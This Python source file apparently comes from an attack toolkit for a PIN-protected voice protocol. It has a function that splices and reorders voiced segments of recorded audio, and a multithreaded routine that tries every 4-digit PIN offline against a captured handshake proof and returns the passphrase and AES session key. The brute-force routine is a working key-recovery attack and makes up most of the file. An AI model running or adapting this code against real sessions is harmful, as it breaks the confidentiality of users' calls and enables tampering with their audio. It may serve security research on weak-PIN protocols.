import hmac
import time
from typing import Callable, Iterable, List, Optional


def splice_voice(pcm: bytes, rate: int, order: Optional[List[int]] = None,
                 win_ms: int = 20, thresh_ratio: float = 0.08, min_gap_ms: int = 120,
                 gap_ms: int = 80) -> bytes:
    import numpy as np
    x = np.frombuffer(pcm[: len(pcm) // 2 * 2], dtype="<i2")
    if len(x) == 0:
        return pcm
    win = max(1, rate * win_ms // 1000)
    nwin = len(x) // win
    if nwin < 2:
        return pcm
    xf = x.astype(np.float32)
    energy = np.sqrt(np.array([np.mean(xf[i * win:(i + 1) * win] ** 2) for i in range(nwin)]) + 1e-9)
    thr = energy.max() * thresh_ratio
    voiced = energy > thr
    gap = max(1, min_gap_ms // win_ms)
    segs, i = [], 0
    while i < nwin:
        if voiced[i]:
            j, silence = i, 0
            while j < nwin and (voiced[j] or silence < gap):
                silence = 0 if voiced[j] else silence + 1
                j += 1
            segs.append((i * win, min(j * win, len(x))))
            i = j
        else:
            i += 1
    if len(segs) < 2:
        k = 6
        step = max(1, len(x) // k)
        segs = [(p, min(p + step, len(x))) for p in range(0, step * k, step)]
    if order is None:
        order = list(reversed(range(len(segs))))
    silence_gap = np.zeros(int(rate * gap_ms / 1000), dtype="<i2")
    out = []
    for idx in order:
        if 0 <= idx < len(segs):
            a, b = segs[idx]
            out.append(x[a:b])
            out.append(silence_gap)
    spliced = np.concatenate(out) if out else x
    return spliced.astype("<i2").tobytes()


def pin_candidates(digits: int = 4) -> Iterable[str]:
    fmt = "%0" + str(digits) + "d"
    for i in range(10 ** digits):
        yield fmt % i


def brute_force_passphrase(name_i: str, name_r: str, nonce_i: bytes, nonce_r: bytes,
                           received_proof: bytes, role: bytes = b"R",
                           iterations: Optional[int] = None,
                           candidates: Optional[Iterable[str]] = None,
                           on_progress: Optional[Callable[[int], None]] = None,
                           progress_every: int = 1000,
                           workers: Optional[int] = None) -> dict:
    import os
    import threading

    from . import protocol as P
    from .keys import PBKDF2_ITERATIONS, proof as make_proof
    iters = PBKDF2_ITERATIONS if iterations is None else iterations
    cands = list(pin_candidates() if candidates is None else candidates)
    if workers is None:
        workers = max(1, min(os.cpu_count() or 1, 16))
    workers = max(1, min(workers, len(cands) or 1))
    t = time.time()
    stop = threading.Event()
    found: dict = {}
    lock = threading.Lock()
    total = [0]

    def worker(sub):
        local = 0
        for cand in sub:
            if stop.is_set():
                break
            local += 1
            akey, transcript, lk = P.recompute_session(cand, name_i, name_r, nonce_i, nonce_r, iters)
            if hmac.compare_digest(make_proof(akey, role, transcript), received_proof):
                with lock:
                    found["passphrase"], found["aes_key"] = cand, lk.aes
                stop.set()
                break
            if on_progress and local >= progress_every:
                with lock:
                    total[0] += local
                    seen = total[0]
                local = 0
                on_progress(seen)
        with lock:
            total[0] += local

    subs = [cands[i::workers] for i in range(workers)]
    threads = [threading.Thread(target=worker, args=(s,), daemon=True) for s in subs]
    for th in threads:
        th.start()
    for th in threads:
        th.join()
    secs = time.time() - t
    if found:
        return {"success": True, "passphrase": found["passphrase"], "aes_key": found["aes_key"],
                "tries": total[0], "secs": secs}
    return {"success": False, "passphrase": None, "aes_key": None, "tries": total[0], "secs": secs}
